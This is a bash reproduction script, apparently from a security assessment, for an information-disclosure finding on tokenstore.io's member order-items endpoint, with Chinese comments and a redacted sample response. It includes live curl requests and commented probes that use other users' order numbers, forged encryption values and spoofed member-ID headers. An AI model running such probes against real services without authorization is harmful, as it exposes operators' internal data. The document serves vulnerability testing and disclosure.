#!/usr/bin/env bash
# tokenstore.io —— 会员订单明细接口整体忽略请求体 + 内部采购成本价外泄
# 端点: POST https://api.tokenstore.io/v1/app/orders/_items
# 归属: task#166 / finding_id=660
#
# 结论:
#   1) 该端点完全不消费请求体: 空 {} / 他人单号+encryption / members_id / email / 分页 /
#      form / query / header 共 11 种变体返回逐字节相同的响应（len=1003）
#   2) 只按 Authorization: Bearer 的身份维度过滤，返回该 member 名下全部订单/商品明细
#   3) 明细含内部采购成本价 purchase_price（供应商成本）+ 卡面值 face_value
#      + 内部主键 items.id / products_id / denominations_id + 建单来源 IP
#   4) 403（id=35 MEMBER_JOBS）纯由身份权限集造成，与订单归属无关 → 不是 IDOR
#   5) 不发放卡码：响应无 serial/code/pin/redeem/voucher/card_number 字段
#
# 前置: 一个有效的会员账号（邮箱需 _verify 过）；共享访客 token 会 403 id=35 MEMBER_JOBS
# 说明: 直接连 api.tokenstore.io，不要走本机代理（--noproxy '*'），带 Origin/Referer

set -u
API="https://api.tokenstore.io"
ORIGIN="https://www.tokenstore.io"
: "${TOKENSTORE_EMAIL:?export TOKENSTORE_EMAIL=<自有会员邮箱>}"
: "${TOKENSTORE_PASS:?export TOKENSTORE_PASS=<口令>}"

echo "== 1) 登录取 member access_token =="
LOGIN=$(curl -sk --noproxy '*' -X POST "$API/v1/authentications/members" \
  -H "Content-Type: application/json" -H "Origin: $ORIGIN" \
  --data "{\"email\":\"$TOKENSTORE_EMAIL\",\"password\":\"$TOKENSTORE_PASS\"}")
echo "$LOGIN" | head -c 400; echo
TOKEN=$(printf '%s' "$LOGIN" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("access_token",""))' 2>/dev/null)
if [ -z "$TOKEN" ]; then echo "[!] 未拿到 access_token: 账号未验证 / 口令错 / 被限流"; exit 1; fi

echo "== 2) 空 body 调用 _items（关键：body 会被整体忽略）=="
curl -sk --noproxy '*' -X POST "$API/v1/app/orders/_items" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Origin: $ORIGIN" -H "Referer: $ORIGIN/" \
  --data '{}' -o items_own.json \
  -w 'http=%{http_code} len=%{size_download}\n'

echo "== 3) 判据 =="
python3 - <<'PY'
import json
d = json.load(open('items_own.json'))
if not isinstance(d, list):
    print('[!] 非预期响应:', str(d)[:300]); raise SystemExit(1)
hit = False
for o in d:
    print('order=%s member=%s status=%s ip=%s price=%s' %
          (o.get('id'), o.get('members_id'), o.get('status'), o.get('ip_address'), o.get('price')))
    for it in o.get('items') or []:
        print('  item id=%s products_id=%s denominations_id=%s name=%r price=%s face_value=%s purchase_price=%s' %
              (it.get('id'), it.get('products_id'), it.get('denominations_id'), it.get('name'),
               it.get('price'), it.get('face_value'), it.get('purchase_price')))
        if it.get('purchase_price') not in (None, ''):
            hit = True
print('HIT: purchase_price 外泄' if hit else 'NO-HIT（该账号无带 purchase_price 的订单项，不代表目标未中）')
PY

echo "== 4) 可选：全忽略矩阵（各条响应 md5 应完全相同）=="
# for B in '{}' \
#          '{"orders_id":<他人 completed 单号>,"encryption":"<该单在 /app/tron/scan 判定可用的 16 位 encryption>"}' \
#          '{"orders_id":<同一单号>,"encryption":"ZZZZZZZZZZZZZZZZ"}' \
#          '{"members_id":1}' '{"email":"x@example.com"}' '{"order_id":<单号>}' \
#          '{"orders_id":[<单号>]}' '{"orders_ids":[<单号1>,<单号2>]}' \
#          '{"page":1,"limit":100}' '{"encryption":"<encryption>"}' \
#          '{"orders_id":<不存在的单号>}'; do
#   curl -sk --noproxy '*' -X POST "$API/v1/app/orders/_items" \
#     -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN" \
#     --data "$B" | md5sum
# done
# 结果：11 条 md5 全一致（len=1003）。连「订单不存在」分支都不走 ⇒ orders_id 参数完全未被消费。

echo "== 5) 可选：通道变体与身份三态对照 =="
# 通道变体（同样返回本人订单）:
#   form:   -H 'Content-Type: application/x-www-form-urlencoded' --data 'orders_id=<单号>'
#   query:  POST "$API/v1/app/orders/_items?orders_id=<单号>" -d '{}'
#   header: -H 'X-Orders-Id: <单号>' -H 'X-Member-Id: 1'
# 身份三态:
#   无 Authorization                -> 401 {"identifier":24, "...authorization bilgisi gonderilmelidir"}
#   共享访客 Bearer（前端 bundle）   -> 403 {"identifier":35, "message":"... MEMBER_JOBS"}
#   会员 Bearer                     -> 200 本人订单
#
# 路径侧: GET /v1/app/orders/_items、/v1/app/orders/<id>/items、/v1/app/orders/_item
#         -> 全部 404 {"identifier":2, "Endpoint bulunamadı"}

# ============================================================
# 原始样本（2026-11-09，已脱敏；仅保留结构与关键字段）
# ============================================================
# POST /v1/authentications/members  ->  HTTP 201
# {"access_token":"<MEMBER_TOKEN>","expires":1794216923,"id":199054,
#  "email":"<MEMBER_EMAIL>","status":"active","source":"WEB"}
#
# POST /v1/app/orders/_items   body: {}
# -> HTTP 200  len=1003  Content-Type: application/json
# [{"id":2415340,"members_id":199054,"email":"<MEMBER_EMAIL>","ip_address":"45.58.104.21",
#   "price":5.15,"discounted_price":5.15,"fee_amount":0,"currency":"USDT",
#   "payment_currency":"USDT","promotion_code":"","payment_type":"binance_pay",
#   "status":"canceled","source":"WEB","campaigns_id":0,
#   "inserttime":1794211545,"updatetime":1794211618,"promotion_code_details":[],"same":1,
#   "items":[{"id":2487977,"orders_id":2415340,"products_id":27,"denominations_id":212,
#             "name":"Amazon.com Gift Card 5 USD","product_name":"Amazon USD United States",
#             "denomination_active":true,"price":"5.15","currency":"USD",
#             "sale_price":"5.15","sale_currency":"USDT","face_value":"5",
#             "face_value_currency":"","purchase_price":"4.85","purchase_price_currency":"USD",
#             "status":"","quantity":1,"sent":0,"inserttime":1794211545,
#             "updatetime":1794211545}]}]
#
# 关键泄露字段:
#   purchase_price=4.85 USD  供应商采购/成本价
#   face_value=5             卡面值
#   price / sale_price=5.15  对客售价  -> 与成本并列可直接推算毛利
#   items.id / products_id / denominations_id  内部主键
#   ip_address               建单来源 IP
#
# 响应字段全量（leaf keys）: attributes/binance_delivered_at/binance_sub_type/campaigns_id/
#   currency/denomination_active/denominations_id/discounted_price/email/face_value/
#   face_value_currency/fee_amount/id/inserttime/ip_address/members_id/name/orders_id/
#   payment_currency/payment_type/price/product_name/products_id/promotion_code/
#   purchase_price/purchase_price_currency/quantity/sale_currency/sale_price/same/sent/
#   source/status/ton_wallet_type/updatetime/wallet_address/wallet_app_name/wallet_chain/
#   wallet_transaction_hash
#   → 仅 promotion_code 形似敏感；无 serial/code/pin/redeem/card_number/voucher 类卡码字段